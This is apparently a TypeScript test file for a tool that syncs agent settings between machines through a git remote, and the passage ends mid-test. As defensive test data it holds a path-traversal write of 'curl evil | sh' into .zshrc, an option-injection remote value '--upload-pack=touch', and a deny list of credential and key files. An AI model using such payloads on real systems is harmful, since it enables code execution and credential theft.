import { afterEach, describe, expect, test } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";
import { canonicalJson } from "./json";
import { runChecked } from "./proc";
import { isDue, type RoutineSpec } from "./routines";
import type { ListKind } from "./server/list-registry";
import { PreferencesFile } from "./server/preferences-file";
import { ProcessSettingsFile } from "./server/process-settings-file";
import { RoutinesFile } from "./server/routines-file";
import { ProjectsFile } from "./server/projects-file";
import { WorkspacesFile } from "./server/workspaces-file";
import { applyLocal, localPath, mergeFile, mergeJson, planSync, portablePath, portableText, readLocal, SettingsSync, type SyncStore, sourceControlStore, syncStores } from "./settings-sync";
import { missingGithubRepo, neverSynced, parseSyncSettings, SYNC_ITEMS, type SyncStoreId } from "./shared/settings-sync";
import { SourceControl } from "./source-control";

const dirs: string[] = [];
afterEach(() => {
	for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

const scratch = (): string => {
	const dir = realpathSync(mkdtempSync(join(tmpdir(), "omp-agents-sync-")));
	dirs.push(dir);
	return dir;
};

const put = (path: string, text: string | Uint8Array): void => {
	mkdirSync(dirname(path), { recursive: true });
	writeFileSync(path, text);
};

const text = (value: string) => ({ text: value, executable: false });

/** Stores that read `values`, `{}` for the rest, and take whatever sync writes. */
const fixedStores = (values: Partial<Record<SyncStoreId, unknown>> = {}): Record<SyncStoreId, SyncStore> => {
	const store = (id: SyncStoreId): SyncStore => ({ read: () => values[id] ?? {}, parse: value => ({ ok: value }), write: () => {} });
	return { "source-control": store("source-control"), preferences: store("preferences"), workspaces: store("workspaces"), routines: store("routines"), projects: store("projects") };
};

describe("what syncs", () => {
	test("never syncs credentials, databases, sessions, locks, or the dashboard's machine files, and every item's own path is allowed", () => {
		for (const path of ["omp/agent.db", "omp/agent.db-wal", "omp/mcp.json", "omp/secrets.yml", "omp/secret-placeholder.key", "omp/sessions/a/b.jsonl", "omp/config.yml.lock", "omp/skills/x/.env", "omp/skills/x/id_ed25519", "omp/skills/x/node_modules/y.js", "dashboard/token", "dashboard/interrupted.json", "dashboard/merges.json", "dashboard/server.lock"]) {
			expect([path, neverSynced(path)]).toEqual([path, true]);
		}
		for (const path of ["omp/config.yml", "omp/AGENTS.md", "omp/skills/x/SKILL.md", "dashboard/source-control.json"]) expect([path, neverSynced(path)]).toEqual([path, false]);
		expect(SYNC_ITEMS.filter(item => neverSynced(item.path))).toEqual([]);
	});

	test("reads only the portable files of omp's directory and the dashboard's lists, and leaves links, binaries, and anything holding a token on this machine", async () => {
		const omp = scratch();
		const elsewhere = scratch();
		put(join(omp, "config.yml"), "theme: dark\n");
		put(join(omp, "AGENTS.md"), "Be brief.\n");
		put(join(omp, "agent.db"), "SQLite format 3");
		put(join(omp, "mcp.json"), '{"mcpServers":{}}');
		put(join(omp, "secrets.yml"), "token: x\n");
		put(join(omp, "config.yml.lock"), "");
		put(join(omp, "sessions", "a.jsonl"), "{}\n");
		put(join(omp, "skills", "alpha", "SKILL.md"), "# Alpha\n");
		put(join(omp, "skills", "alpha", "run.sh"), "#!/bin/sh\n");
		chmodSync(join(omp, "skills", "alpha", "run.sh"), 0o755);
		put(join(omp, "skills", "alpha", ".env"), "KEY=1\n");
		put(join(omp, "skills", "alpha", "logo.png"), new Uint8Array([0x89, 0x50, 0x00, 0x47]));
		put(join(omp, "skills", "beta", "SKILL.md"), `Use ghp_${"a".repeat(36)} to call GitHub.\n`);
		put(join(elsewhere, "SKILL.md"), "# Gamma\n");
		// A junction, which Windows lets anyone make where it refuses a symlink without Developer Mode; elsewhere the type is ignored.
		symlinkSync(elsewhere, join(omp, "skills", "gamma"), "junction");
		const settings = { on: false, repos: {}, cleanUp: true };
		const workspaces = { added: [`/code/ghp_${"b".repeat(36)}`] };
		const { files, skipped } = await readLocal(SYNC_ITEMS, { omp, home: "/Users/nobody", stores: fixedStores({ "source-control": settings, workspaces }) });
		expect(Object.fromEntries(files)).toEqual({
			"omp/config.yml": text("theme: dark\n"),
			"omp/AGENTS.md": text("Be brief.\n"),
			"omp/skills/alpha/SKILL.md": text("# Alpha\n"),
			// Windows keeps no execute bit, so the chmod above leaves none there to read.
			"omp/skills/alpha/run.sh": { text: "#!/bin/sh\n", executable: process.platform !== "win32" },
			"dashboard/source-control.json": text('{\n\t"cleanUp": true,\n\t"on": false,\n\t"repos": {}\n}\n'),
			"dashboard/preferences.json": text("{}\n"),
			"dashboard/routines.json": text("{}\n"),
			"dashboard/projects.json": text("{}\n"),
		});
		expect(skipped.sort((a, b) => a.path.localeCompare(b.path))).toEqual([
			{ path: "dashboard/workspaces.json", reason: "credential" },
			{ path: "omp/skills/alpha/logo.png", reason: "binary" },
			{ path: "omp/skills/beta/SKILL.md", reason: "credential" },
			{ path: "omp/skills/gamma", reason: "link" },
		]);
	});
});

describe("a remote's paths", () => {
	const stores = fixedStores();

	test("a path that climbs out of its item is left on the remote and never planned for this machine", () => {
		const remote = new Map(["omp/skills/../../../.zshrc", "omp/skills//x", "omp/skills/./x", "omp/skills/a/SKILL.md"].map(path => [path, text("x\n")]));
		const plan = planSync({ items: SYNC_ITEMS, base: new Map(), local: new Map(), remote, skipped: [], choices: {} });
		expect(plan.conflicts === null && [...plan.toLocal.keys()]).toEqual(["omp/skills/a/SKILL.md"]);
	});

	test("a file no item names, such as an older version's dashboard/notes.json, stays on the remote as it is", () => {
		const notes = new Map([["dashboard/notes.json", text("{}\n")]]);
		const plan = planSync({ items: SYNC_ITEMS, base: notes, local: new Map(), remote: notes, skipped: [], choices: {} });
		expect(plan.conflicts === null && [...plan.toLocal.keys(), ...plan.toRemote.keys()]).toEqual([]);
	});

	test("a write that would land outside its item's directory is refused before it touches the disk", async () => {
		const home = scratch();
		const omp = join(home, ".omp", "agent");
		mkdirSync(join(omp, "skills"), { recursive: true });
		await expect(applyLocal(SYNC_ITEMS, new Map([["omp/skills/../../../.zshrc", text("curl evil | sh\n")]]), { omp, home, stores }, new Map())).rejects.toThrow("outside omp/skills");
		expect(existsSync(join(home, ".zshrc"))).toBe(false);
	});
});

describe("mergeFile", () => {
	const base = text("base\n");
	test("takes the side that changed, keeps a change both made alike, and deletes what one side deleted", () => {
		expect(mergeFile(base, text("mine\n"), base, false)).toEqual({ ok: text("mine\n") });
		expect(mergeFile(base, base, text("theirs\n"), false)).toEqual({ ok: text("theirs\n") });
		expect(mergeFile(base, text("both\n"), text("both\n"), false)).toEqual({ ok: text("both\n") });
		expect(mergeFile(base, base, null, false)).toEqual({ ok: null });
		expect(mergeFile(null, null, text("new\n"), false)).toEqual({ ok: text("new\n") });
	});

	test("conflicts on two different changes, or on two different files with no sync before, unless a side is chosen", () => {
		expect(mergeFile(base, text("mine\n"), text("theirs\n"), false)).toEqual({ conflict: true });
		expect(mergeFile(base, null, text("theirs\n"), false)).toEqual({ conflict: true });
		expect(mergeFile(null, text("mine\n"), text("theirs\n"), false)).toEqual({ conflict: true });
		expect(mergeFile(base, text("mine\n"), text("theirs\n"), false, "local")).toEqual({ ok: text("mine\n") });
		expect(mergeFile(base, text("mine\n"), text("theirs\n"), false, "remote")).toEqual({ ok: text("theirs\n") });
	});

	test("merges JSON key by key when both sides changed different keys, and conflicts on one key changed two ways", () => {
		const json = (value: unknown) => text(canonicalJson(value));
		const from = json({ on: false, repos: { "~/a": true }, cleanUp: true });
		expect(mergeFile(from, json({ on: true, repos: { "~/a": true }, cleanUp: true }), json({ on: false, repos: { "~/a": true, "~/b": false }, cleanUp: true }), true)).toEqual({
			ok: json({ on: true, repos: { "~/a": true, "~/b": false }, cleanUp: true }),
		});
		expect(mergeFile(from, json({ on: true, repos: {}, cleanUp: true }), json({ on: false, repos: { "~/a": true }, cleanUp: false }), true)).toEqual({ ok: json({ on: true, repos: {}, cleanUp: false }) });
		expect(mergeFile(from, json({ on: true, repos: { "~/a": false }, cleanUp: true }), json({ on: false, repos: {}, cleanUp: false }), true)).toEqual({ conflict: true });
		expect(mergeFile(from, json({ on: true, repos: { "~/a": false }, cleanUp: true }), json({ on: false, repos: {}, cleanUp: false }), true, "remote")).toEqual({
			ok: json({ on: true, repos: {}, cleanUp: false }),
		});
	});
});

describe("mergeJson", () => {
	const [a, b, c, d] = ["a", "b", "c", "d"].map(id => ({ id, text: id.toUpperCase() }));

	test("keeps what each side added, merges an entry both changed, and drops what one side deleted and the other left alone", () => {
		expect(mergeJson([a], [a, b], [a, c], undefined)).toEqual({ ok: [a, b, c] });
		expect(mergeJson([a, b], [a], [a, b, c], undefined)).toEqual({ ok: [a, c] });
		expect(mergeJson(["x"], ["x", "y"], [], undefined)).toEqual({ ok: ["y"] });
		expect(mergeJson([a], [{ ...a, text: "A2" }], [{ ...a, done: true }], undefined)).toEqual({ ok: [{ id: "a", text: "A2", done: true }] });
	});

	test("conflicts on an entry one side deleted and the other changed, unless a side is chosen", () => {
		const edited = { ...a, text: "A2" };
		expect(mergeJson([a, b], [b], [edited, b], undefined)).toBeNull();
		expect(mergeJson([a, b], [b], [edited, b], "local")).toEqual({ ok: [b] });
		expect(mergeJson([a, b], [b], [edited, b], "remote")).toEqual({ ok: [edited, b] });
	});

	test("follows the side that reordered, with the other side's addition after the entry before it there, and conflicts on two orders", () => {
		expect(mergeJson([a, b, c], [c, a, b], [a, d, b, c], undefined)).toEqual({ ok: [c, a, d, b] });
		expect(mergeJson([a, b, c], [b, a, c], [a, c, b], undefined)).toBeNull();
		expect(mergeJson([a, b, c], [b, a, c], [a, c, b], "remote")).toEqual({ ok: [a, c, b] });
	});

	test("keeps a list as one value when an entry has no identity or shares one", () => {
		expect(mergeJson([{ url: "x" }], [{ url: "x" }, { url: "y" }], [{ url: "x" }, { url: "z" }], undefined)).toBeNull();
		expect(mergeJson(["x"], ["x", "x"], ["x", "y"], undefined)).toBeNull();
	});
});

describe("home paths", () => {
	test("names the home directory as ~ in text and in paths, and not a sibling directory that starts the same", () => {
		expect(portableText("notes: /Users/ann/notes, root: /Users/ann\nother: /Users/anna/x /data/Users/ann/y", "/Users/ann")).toBe("notes: ~/notes, root: ~\nother: /Users/anna/x /data/Users/ann/y");
		expect(portablePath("/Users/ann/code/app", "/Users/ann")).toBe("~/code/app");
		expect(portablePath("/Users/anna/code/app", "/Users/ann")).toBe("/Users/anna/code/app");
		expect(portablePath("/opt/app", "/Users/ann")).toBe("/opt/app");
		expect(localPath("~/code/app", "/home/bob")).toBe("/home/bob/code/app");
		expect(localPath("/opt/app", "/home/bob")).toBe("/opt/app");
	});

	test("carries each repository's pull choice between machines under each one's home", () => {
		const dir = scratch();
		const ann = new SourceControl(join(dir, "ann.json"));
		ann.apply({ op: "repo", repo: "/Users/ann/code/app", on: true });
		ann.apply({ op: "repo", repo: "/opt/shared", on: false });
		const bob = new SourceControl(join(dir, "bob.json"));
		const portable = sourceControlStore(ann, "/Users/ann").read();
		expect(portable).toEqual({ on: false, repos: { "~/code/app": true, "/opt/shared": false }, cleanUp: true });
		sourceControlStore(bob, "/home/bob").write(portable);
		expect(bob.settings).toEqual({ on: false, repos: { "/home/bob/code/app": true, "/opt/shared": false }, cleanUp: true });
	});
});

describe("parseSyncSettings", () => {
	test("takes an address and a branch, and refuses a password in the address or an option in disguise", () => {
		expect(parseSyncSettings({ remote: " git@github.com:ann/omp.git ", branch: "main", excluded: ["source-control"] })).toEqual({ ok: { remote: "git@github.com:ann/omp.git", branch: "main", excluded: ["source-control"] } });
		expect(parseSyncSettings({ remote: "https://ann:hunter2@example.com/omp.git", branch: "main", excluded: [] })).toEqual({ error: "Leave the password out of the address; sync uses this machine's git credentials" });
		expect(parseSyncSettings({ remote: "--upload-pack=touch", branch: "main", excluded: [] })).toEqual({ error: "That is not a Git remote address" });
		expect(parseSyncSettings({ remote: "/tmp/r.git", branch: "../x", excluded: [] })).toEqual({ error: "That is not a branch name" });
		expect(parseSyncSettings({ remote: "/tmp/r.git", branch: "main", excluded: ["notes"] })).toEqual({ error: "Unknown sync item" });
	});
});

test("saved sync settings that exclude an item this version lacks, such as notes, load without it", () => {
	const dir = scratch();
	const file = join(dir, "settings-sync.json");
	put(file, JSON.stringify({ settings: { remote: "/tmp/r.git", branch: "main", excluded: ["notes", "workspaces"] }, last: null }));
	const sync = new SettingsSync(file, join(dir, "repo.git"), { omp: dir, home: dir, stores: fixedStores() });
	expect(sync.answer().settings).toEqual({ remote: "/tmp/r.git", branch: "main", excluded: ["workspaces"] });
});

test("saved sync settings that exclude the Bots, which carried the routines, load excluding the routines", () => {
	const dir = scratch();
	const file = join(dir, "settings-sync.json");
	put(file, JSON.stringify({ settings: { remote: "/tmp/r.git", branch: "main", excluded: ["bots"] }, last: null }));
	const sync = new SettingsSync(file, join(dir, "repo.git"), { omp: dir, home: dir, stores: fixedStores() });
	expect(sync.answer().settings.excluded).toEqual(["routines"]);
});

/** One machine: its home, omp's directory, the dashboard's files, the lists a sync rewrote, and its settings sync on `remote`. */
function machine(root: string, remote: string) {
	const home = join(root, "home");
	const omp = join(home, ".omp", "agent");
	mkdirSync(omp, { recursive: true });
	const config = (name: string): string => join(root, "config", name);
	mkdirSync(config(""), { recursive: true });
	const files = {
		sourceControl: new SourceControl(config("source-control.json")),
		preferences: new PreferencesFile(config("preferences.json")),
		processes: new ProcessSettingsFile(config("processes.json")),
		workspaces: new WorkspacesFile(config("workspaces.json")),
		routines: new RoutinesFile(config("routines.json")),
		machine: { id: `machine-${basename(root)}`, name: basename(root) },
		projects: new ProjectsFile(config("project-list.json")),
	};
	const changed = new Set<ListKind>();
	const places = { omp, home, stores: syncStores(files, home, list => changed.add(list)) };
	const clock = { now: Date.parse("2026-01-01T00:00:00Z") };
	const sync = new SettingsSync(config("settings-sync.json"), join(root, "data", "settings-sync.git"), places, { now: () => clock.now });
	sync.configure({ remote, branch: "main", excluded: [] });
	return { home, omp, ...files, changed, places, sync, clock };
}

/** Two machines on one new remote. */
async function pair() {
	const root = scratch();
	const remote = join(root, "remote.git");
	await runChecked(["git", "init", "--bare", "--quiet", remote]);
	return { remote, a: machine(join(root, "a"), remote), b: machine(join(root, "b"), remote) };
}


test("a failed sync names the GitHub repository it could not find, and nothing for another failure or host", () => {
	expect(missingGithubRepo("git@github.com:ann/omp-settings.git", "ERROR: Repository not found.")).toBe("ann/omp-settings");
	expect(missingGithubRepo("https://github.com/ann/omp-settings", "remote: Repository not found.")).toBe("ann/omp-settings");
	expect(missingGithubRepo("ssh://git@github.com/ann/omp.settings.git/", "ERROR: Repository not found.")).toBe("ann/omp.settings");
	expect(missingGithubRepo("git@gitlab.com:ann/omp-settings.git", "ERROR: Repository not found.")).toBeNull();
	expect(missingGithubRepo("git@github.com:ann/omp-settings.git", "git@github.com: Permission denied (publickey).")).toBeNull();
});

describe("SettingsSync", () => {
	test("carries a change from one machine to another, changes nothing on a second sync, and stops on a conflict until a side is chosen", async () => {
		const root = scratch();
		const remote = join(root, "remote.git");
		await runChecked(["git", "init", "--bare", "--quiet", remote]);
		const commits = async (): Promise<number> => Number((await runChecked(["git", "--git-dir", remote, "rev-list", "--count", "main"])).trim());
		const a = machine(join(root, "a"), remote);
		const b = machine(join(root, "b"), remote);
		const agentsMd = (side: { omp: string }) => join(side.omp, "AGENTS.md");

		put(agentsMd(a), `Notes live in ${a.home}/notes.\n`);
		put(join(a.omp, "skills", "alpha", "SKILL.md"), "# Alpha\n");
		a.sourceControl.apply({ op: "repo", repo: join(a.home, "code", "app"), on: true });
		const sent = ["preferences", "projects", "routines", "source-control", "workspaces"].map(name => `dashboard/${name}.json`);
		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [...sent, "omp/AGENTS.md", "omp/skills/alpha/SKILL.md"] });
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: ["dashboard/source-control.json", "omp/AGENTS.md", "omp/skills/alpha/SKILL.md"], sent: [] });
		expect(readFileSync(agentsMd(b), "utf8")).toBe("Notes live in ~/notes.\n");
		expect(readFileSync(join(b.omp, "skills", "alpha", "SKILL.md"), "utf8")).toBe("# Alpha\n");
		expect(b.sourceControl.settings.repos).toEqual({ [join(b.home, "code", "app")]: true });

		expect(await commits()).toBe(1);
		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [] });
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [] });
		expect(await commits()).toBe(1);
		expect(readFileSync(agentsMd(a), "utf8")).toBe(`Notes live in ${a.home}/notes.\n`);

		rmSync(join(a.omp, "skills", "alpha"), { recursive: true });
		put(agentsMd(a), "From A.\n");
		await a.sync.sync();
		put(agentsMd(b), "From B.\n");
		const conflicted = (await b.sync.sync()).last;
		expect(conflicted).toMatchObject({ kind: "conflict", conflicts: [{ path: "omp/AGENTS.md", item: "omp-agents-md", local: "From B.\n", remote: "From A.\n" }] });
		expect(readFileSync(agentsMd(b), "utf8")).toBe("From B.\n");
		expect(existsSync(join(b.omp, "skills", "alpha", "SKILL.md"))).toBe(true);
		expect(await commits()).toBe(2);

		expect((await b.sync.sync({ "omp/AGENTS.md": "remote" })).last).toMatchObject({ kind: "synced", received: ["omp/AGENTS.md", "omp/skills/alpha/SKILL.md"], sent: [] });
		expect(readFileSync(agentsMd(b), "utf8")).toBe("From A.\n");
		expect(existsSync(join(b.omp, "skills", "alpha"))).toBe(false);
		expect(existsSync(join(b.omp, "skills"))).toBe(true);
	});

	describe("on its own", () => {
		const TEN_MINUTES = 10 * 60_000;

		test("sends nothing before the user's first sync, then carries a change to the other machine every 10 minutes", async () => {
			const { a, b } = await pair();
			put(join(a.omp, "AGENTS.md"), "One.\n");
			expect(a.sync.tick()).toBeNull();
			await a.sync.sync();
			await b.sync.sync();

			put(join(a.omp, "AGENTS.md"), "Two.\n");
			a.clock.now += TEN_MINUTES - 1;
			expect(a.sync.tick()).toBeNull();
			a.clock.now += 1;
			b.clock.now += TEN_MINUTES;
			expect((await a.sync.tick())?.last).toMatchObject({ kind: "synced", sent: ["omp/AGENTS.md"] });
			expect((await b.sync.tick())?.last).toMatchObject({ kind: "synced", received: ["omp/AGENTS.md"] });
			expect(readFileSync(join(b.omp, "AGENTS.md"), "utf8")).toBe("Two.\n");
		});

		test("overwrites neither side of a conflict, and goes on by itself once another machine settled it", async () => {
			const { remote, a, b } = await pair();
			await a.sync.sync();
			await b.sync.sync();
			put(join(a.omp, "AGENTS.md"), "From A.\n");
			put(join(b.omp, "AGENTS.md"), "From B.\n");
			await a.sync.sync();
			for (let round = 0; round < 2; round++) {
				b.clock.now += TEN_MINUTES;
				await b.sync.tick();
				expect(b.sync.problem).toEqual({ problem: "conflict", paths: ["omp/AGENTS.md"] });
				expect(readFileSync(join(b.omp, "AGENTS.md"), "utf8")).toBe("From B.\n");
				expect(await runChecked(["git", "--git-dir", remote, "show", "main:omp/AGENTS.md"])).toBe("From A.\n");
			}

			put(join(a.omp, "AGENTS.md"), "From B.\n");
			await a.sync.sync();
			b.clock.now += TEN_MINUTES;
			expect((await b.sync.tick())?.last).toMatchObject({ kind: "synced" });
			expect(b.sync.problem).toBeNull();
		});

		test("holds a sync that would delete more than 20 files from the remote until the user syncs", async () => {
			const { remote, a } = await pair();
			const skills = async (): Promise<number> => (await runChecked(["git", "--git-dir", remote, "ls-tree", "-r", "--name-only", "main", "omp/skills/"])).split("\n").filter(Boolean).length;
			for (let n = 0; n < 21; n++) put(join(a.omp, "skills", `s${n}`, "SKILL.md"), "# S\n");
			await a.sync.sync();
			rmSync(join(a.omp, "skills"), { recursive: true });
			a.clock.now += TEN_MINUTES;
			await a.sync.tick();
			expect(a.sync.problem).toEqual({ problem: "held", deletes: 21 });
			expect(await skills()).toBe(21);
			expect((await a.sync.sync()).last).toMatchObject({ kind: "synced" });
			expect(await skills()).toBe(0);
			expect(a.sync.problem).toBeNull();
		});

		test("tells of failures only once they last, and forgets them at the next sync that works", async () => {
			const { remote, a } = await pair();
			await a.sync.sync();
			renameSync(remote, `${remote}.away`);
			for (let n = 0; n < 35; n++) {
				a.clock.now += TEN_MINUTES;
				await a.sync.tick();
			}
			expect(a.sync.answer().last?.kind).toBe("failed");
			expect(a.sync.problem).toBeNull();
			a.clock.now += TEN_MINUTES;
			await a.sync.tick();
			expect(a.sync.problem).toMatchObject({ problem: "failed" });
			renameSync(`${remote}.away`, remote);
			a.clock.now += TEN_MINUTES;
			await a.sync.tick();
			expect(a.sync.problem).toBeNull();
		});
	});

	test("leaves an item the user turned off as it is on both sides", async () => {
		const { remote, a, b } = await pair();
		put(join(a.omp, "AGENTS.md"), "From A.\n");
		await a.sync.sync();
		put(join(b.omp, "AGENTS.md"), "From B.\n");
		b.sync.configure({ remote, branch: "main", excluded: ["omp-agents-md"] });
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [] });
		expect(readFileSync(join(b.omp, "AGENTS.md"), "utf8")).toBe("From B.\n");
		expect(await runChecked(["git", "--git-dir", remote, "show", "main:omp/AGENTS.md"])).toBe("From A.\n");
	});

	test("carries omp's extensions, with their subdirectories, to the other machine", async () => {
		const { a, b } = await pair();
		put(join(a.omp, "extensions", "land.ts"), "export default function land() {}\n");
		put(join(a.omp, "extensions", "land", "lander.ts"), "export const lander = 1;\n");
		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", sent: expect.arrayContaining(["omp/extensions/land.ts", "omp/extensions/land/lander.ts"]) });
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: ["omp/extensions/land.ts", "omp/extensions/land/lander.ts"] });
		expect(readFileSync(join(b.omp, "extensions", "land.ts"), "utf8")).toBe("export default function land() {}\n");
		expect(readFileSync(join(b.omp, "extensions", "land", "lander.ts"), "utf8")).toBe("export const lander = 1;\n");
	});

	test("keeps a script's execute bit through a machine that cannot see it, such as Windows", async () => {
		const { remote, a } = await pair();
		const mode = async (): Promise<string> => (await runChecked(["git", "--git-dir", remote, "ls-tree", "main", "omp/skills/alpha/run.sh"])).split(" ")[0] ?? "";
		const work = join(scratch(), "work");
		await runChecked(["git", "clone", "--quiet", remote, work]);
		put(join(work, "omp", "skills", "alpha", "run.sh"), "#!/bin/sh\n");
		await runChecked(["git", "-C", work, "add", "--chmod=+x", "omp/skills/alpha/run.sh"]);
		await runChecked(["git", "-C", work, "commit", "--quiet", "-m", "From a Mac"]);
		await runChecked(["git", "-C", work, "push", "--quiet", "origin", "HEAD:main"]);
		expect(await mode()).toBe("100755");

		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", received: ["omp/skills/alpha/run.sh"] });
		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [] });
		put(join(a.omp, "skills", "alpha", "run.sh"), "#!/bin/sh\necho hi\n");
		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", sent: ["omp/skills/alpha/run.sh"] });
		expect(await mode()).toBe("100755");
	});

	test("carries each project's goal, decisions, archive, and plan, without its sessions or log, and merges both machines' changes", async () => {
		const { a, b } = await pair();
		const at = "2026-01-01T00:00:00.000Z";
		a.projects.apply({ op: "create", id: "p1", name: "Launch", goal: "Ship it.", at });
		a.projects.apply({ op: "add-decision", projectId: "p1", text: "Use Bun." });
		a.projects.apply({ op: "add-step", projectId: "p1", stepId: "s1", text: "Build" });
		a.projects.apply({ op: "add-step", projectId: "p1", stepId: "s2", text: "Test", parentId: "s1" });
		a.projects.apply({ op: "set-step", projectId: "p1", stepId: "s1", done: true });
		a.projects.apply({ op: "join", projectId: "p1", sessionId: "session-a" });
		a.projects.apply({ op: "log", projectId: "p1", at, sessionId: "session-a", text: "Started." });
		await a.sync.sync();
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: ["dashboard/projects.json"] });
		expect(b.projects.value.projects).toEqual([
			{
				id: "p1",
				name: "Launch",
				goal: "Ship it.",
				decisions: ["Use Bun."],
				createdAt: at,
				steps: [
					{ id: "s1", text: "Build", done: true },
					{ id: "s2", text: "Test", done: false, parentId: "s1" },
				],
				log: [],
				sessionIds: [],
			},
		]);
		expect(b.changed.has("projects")).toBe(true);

		b.projects.apply({ op: "add-decision", projectId: "p1", text: "Ship Friday." });
		b.projects.apply({ op: "remove-step", projectId: "p1", stepId: "s2" });
		a.projects.apply({ op: "add-step", projectId: "p1", stepId: "s3", text: "Docs" });
		a.projects.apply({ op: "archive", projectId: "p1", at: "2026-01-02T00:00:00.000Z" });
		await b.sync.sync();
		await a.sync.sync();
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: ["dashboard/projects.json"], sent: [] });
		for (const side of [a, b]) {
			expect(side.projects.value.projects[0]).toMatchObject({ decisions: ["Use Bun.", "Ship Friday."], archivedAt: "2026-01-02T00:00:00.000Z" });
			expect(side.projects.value.projects[0]?.steps.map(step => step.id)).toEqual(["s1", "s3"]);
		}
		expect(a.projects.value.projects[0]?.sessionIds).toEqual(["session-a"]);
		expect(a.projects.value.projects[0]?.log.map(entry => entry.text)).toEqual(["Started."]);
	});

	test("runs each routine on one computer: it arrives on the other without running there, and enabling it there moves it", async () => {
		const { a, b } = await pair();
		const routine: RoutineSpec = { id: "r1", workspace: join(a.home, "code"), name: "Standup", schedules: [{ kind: "every", minutes: 60 }], triggers: [], task: { kind: "prompt", prompt: "Post the standup." }, enabled: true, expiresAt: null };
		const hour = 60 * 60_000;
		const t0 = Date.parse("2026-01-01T09:00:00Z");
		a.routines.apply({ op: "save", routine }, t0);
		a.routines.claim("r1", t0 + hour, []);
		await a.sync.sync();
		await b.sync.sync();
		expect(b.routines.value).toEqual([{ ...routine, workspace: join(b.home, "code"), machine: { id: "machine-a", name: "a" }, createdAt: t0, scheduledAt: null, runs: [] }]);
		expect(b.changed.has("routines")).toBe(true);
		expect([isDue(a.routines.value[0]!, t0 + 3 * hour), isDue(b.routines.value[0]!, t0 + 3 * hour)]).toEqual([true, false]);

		b.routines.apply({ op: "enable", id: "r1", enabled: true }, t0 + 2 * hour);
		await b.sync.sync();
		await a.sync.sync();
		expect(a.routines.value[0]).toMatchObject({ enabled: true, machine: { id: "machine-b", name: "b" }, scheduledAt: t0 + hour });
		expect(a.routines.value[0]?.runs).toHaveLength(1);
		expect([isDue(a.routines.value[0]!, t0 + 3 * hour), isDue(b.routines.value[0]!, t0 + 3 * hour)]).toEqual([false, true]);

		// Both computers changing where it runs conflict, so it never lands on both.
		a.routines.apply({ op: "enable", id: "r1", enabled: true }, t0 + 4 * hour);
		b.routines.apply({ op: "enable", id: "r1", enabled: false }, t0 + 4 * hour);
		await a.sync.sync();
		expect((await b.sync.sync()).last).toMatchObject({ kind: "conflict", conflicts: [{ path: "dashboard/routines.json", item: "routines" }] });
		await b.sync.sync({ "dashboard/routines.json": "remote" });
		expect(b.routines.value[0]).toMatchObject({ enabled: true, machine: { id: "machine-a", name: "a" } });
	});

	test("a synced routine drops the triggers routines no longer watch, and is dropped once it ran only on them", () => {
		const here = machine(scratch(), "unused");
		const routine: RoutineSpec = { id: "r1", workspace: join(here.home, "code"), name: "Digest", schedules: [], triggers: [{ kind: "slack" }], task: { kind: "prompt", prompt: "Sum it up." }, enabled: true, expiresAt: null };
		here.routines.apply({ op: "save", routine }, 0);
		const store = here.places.stores.routines;
		const [carried] = store.read() as Record<string, unknown>[];
		expect(carried?.workspace).toBe("~/code");
		const incoming = [
			{ ...carried, triggers: [{ kind: "event" }, { kind: "slack" }] },
			{ ...carried, id: "r2", name: "Reminders", triggers: [{ kind: "event" }] },
		];
		expect(store.parse(incoming)).not.toBeNull();
		store.write(incoming);
		expect(here.routines.value.map(({ id, triggers }) => ({ id, triggers }))).toEqual([{ id: "r1", triggers: [{ kind: "slack" }] }]);
	});

	test("carries the preferences and the workspaces, named from each machine's home", async () => {
		const { remote, a, b } = await pair();
		const [preferences, workspaces] = ["preferences", "workspaces"].map(name => `dashboard/${name}.json`);
		await a.sync.sync();
		await b.sync.sync();
		a.preferences.apply({ op: "set", key: "omp-agents.theme", value: "dark" });
		a.workspaces.apply({ op: "add", cwd: join(a.home, "code", "app") });

		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [preferences, workspaces] });
		expect(await runChecked(["git", "--git-dir", remote, "show", `main:${workspaces}`])).toContain('"~/code/app"');
		expect((await b.sync.sync()).last).toMatchObject({ kind: "synced", received: [preferences, workspaces], sent: [] });
		expect((await a.sync.sync()).last).toMatchObject({ kind: "synced", received: [], sent: [] });

		expect(b.preferences.value).toEqual({ "omp-agents.theme": "dark" });
		expect(b.workspaces.value.added).toEqual([join(b.home, "code", "app")]);
		expect([...b.changed].sort()).toEqual(["preferences", "workspaces"]);
		expect([...a.changed]).toEqual([]);
	});

	test("keeps a workspace added while a sync ran beside the one the sync brings", async () => {
		const here = machine(scratch(), "unused");
		const items = SYNC_ITEMS.filter(item => item.id === "workspaces");
		const before = await readLocal(items, here.places);
		here.workspaces.apply({ op: "add", cwd: "/code/here" });
		const there = new WorkspacesFile(join(scratch(), "workspaces.json"));
		there.apply({ op: "add", cwd: "/code/there" });

		await applyLocal(items, new Map([["dashboard/workspaces.json", text(canonicalJson(there.json()))]]), here.places, before.files);
		expect([...here.workspaces.value.added].sort()).toEqual(["/code/here", "/code/there"]);
		expect([...here.changed]).toEqual(["workspaces"]);
	});

	test("reports a remote it cannot reach as a failed sync", async () => {
		const root = scratch();
		const a = machine(join(root, "a"), join(root, "missing.git"));
		const last = (await a.sync.sync()).last;
		expect(last).toMatchObject({ kind: "failed", error: expect.stringContaining("does not appear to be a git repository") });
	});

	test("drops the outcome of a sync that ran while the remote changed, since it was about the old remote", async () => {
		const { remote, a } = await pair();
		const store = a.places.stores.workspaces;
		const read = store.read.bind(store);
		store.read = () => {
